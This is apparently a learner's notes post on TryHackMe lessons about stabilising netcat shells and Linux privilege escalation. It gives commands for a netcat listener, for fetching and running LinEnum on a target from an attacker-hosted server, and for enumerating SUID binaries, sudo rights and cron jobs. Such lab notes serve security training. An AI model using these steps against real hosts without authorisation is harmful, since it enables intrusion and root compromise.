---
title: "TryHackMe Notes: Shell Stabilisation and Linux Privilege Escalation"
description: "Making a raw netcat shell usable, then enumerating a Linux host for SUID binaries, cron jobs and sudo rights that lead to root."
category: "tryhackme"
date: 2026-12-16
tags: ["tryhackme", "linux", "privilege-escalation"]
featured: false
draft: false
---

A foothold on Linux usually arrives as a raw netcat shell that is barely usable, and turning it into an interactive session is the first skill. After that the question is how a normal user becomes root. These notes cover the TryHackMe material on shell stabilisation and Linux privilege escalation: getting a proper TTY, enumerating the host, and checking the classic local escalation surfaces.

## What I learned

### Stabilising a netcat shell

A plain netcat shell has no job control, no tab completion, no history and no working Ctrl+C. Three approaches were covered, in increasing order of convenience.

**Python pty.** Spawn a pseudo-terminal from inside the existing shell:

```bash
python -c "import pty; pty.spawn('/bin/bash')"
```

Some targets need the interpreter version named explicitly, so swap `python` for `python2` or `python3` as required. Next, set the terminal type so term-dependent commands such as `clear` work:

```bash
export TERM=xterm
```

Then background the shell with Ctrl+Z and, back in your own terminal, run:

```bash
stty raw -echo; fg
```

That does two things. Turning echo off on your own terminal is what gives you tab completion, the arrow keys and Ctrl+C killing processes inside the remote shell; `fg` then brings the shell back to the foreground. It is the combination that makes the shell feel local.

**rlwrap.** `rlwrap` wraps the listener and gives you history, tab autocompletion and the arrow keys the moment you receive a shell, without any step on the target. Some manual stabilisation is still required if you want Ctrl+C to work inside the shell. It is not installed on Kali by default (`sudo apt install rlwrap`), and the listener changes slightly:

```bash
rlwrap nc -lvnp <PORT>
```

Background the shell with Ctrl+Z, then `stty raw -echo; fg` in your own terminal as before.

**socat.** The third option is to use the first netcat shell as a stepping stone into a fuller-featured socat shell. This is limited to Linux targets: a socat shell on Windows is no more stable than the netcat one.

### Enumerating the host with LinEnum

LinEnum is a bash script that gathers the kind of host information a privilege escalation review needs. The workflow is the same one I use for any enumeration script:

```bash
# on the attacker host: serve the script
python -m http.server <PORT>

# on the target
wget http://<LHOST>:<PORT>/LinEnum.sh
chmod +x LinEnum.sh
./LinEnum.sh
```

In practice this is a low-tech file drop: download the script from the author's GitHub repository into a directory on a host the target can reach, serve that directory with a simple Python HTTP server, then `wget` the script on the target. Running it is the start of the review, not the answer: the output tells you what to examine, and each item still needs to be reasoned about.

### SUID and SGID binaries

The SUID bit makes a binary run with the privileges of its owner rather than the calling user, so a root-owned SUID binary that can be coaxed into running arbitrary commands is a path to root. Find the candidates with:

```bash
find / -perm -u=s -type f 2>/dev/null
```

The `2>/dev/null` keeps the noise from unwalkable directories out of the results. What comes back is a list of binaries to review — anything unusual or unnecessary deserves attention, and the standard tools are the usual offenders.

To learn what a given binary can be made to do, GTFOBins is the reference. The workflow was: run the find, list the binaries, then look each promising one up in GTFOBins to see how it can be abused to gain root access. Alongside that, `sudo -l` lists what the current user is permitted to run with sudo — another quick win if anything listed is itself abusable, or if it can be run without a password.

```bash
sudo -l
```

### Cron jobs

The cron daemon is a long-running process that executes commands at specific dates and times, either as one-time events or recurring tasks. A crontab file contains the commands and instructions for it to execute.

```bash
cat /etc/crontab
```

Reading `/etc/crontab` shows what is scheduled and, crucially, as which user. A task that runs as root while pointing at a script or directory that a lower-privileged user can write means the schedule becomes the escalation path. `cat /etc/crontab` is a quick look; the same detail can also appear in user crontabs and in the drop-in directories under `/etc/cron.*`.

### Where to go from here

The notes point at several maintained checklists and methodology references, which are better kept than memorised: the netbiosX Linux privilege escalation checklist, the PayloadsAllTheThings Linux privilege escalation methodology, the total-oscp-guide section, and the guide from payatu. Each covers the same ground this note touches — sudo, SUID, cron, kernel versions, credentials on disk, services — with more depth.

## Key takeaways

- Stabilise first: a pty via `python -c`, `export TERM=xterm`, then Ctrl+Z and `stty raw -echo; fg`. `rlwrap nc -lvnp <PORT>` does most of it up front, and socat only helps on Linux.
- Enumeration output is a checklist, not a finding. LinEnum, `find / -perm -u=s -type f 2>/dev/null`, `sudo -l` and `cat /etc/crontab` each answer a different question: what is on the host, what is setuid, what am I allowed to run, and what runs without me.
- SUID binaries are only dangerous if they can be driven; GTFOBins is where the "how" lives.
- Cron is about ownership and permissions on the paths the schedule touches, not about the schedule itself.
- Keep the methodology references close — the discipline is in checking each surface reliably, not in discovering a novel one.
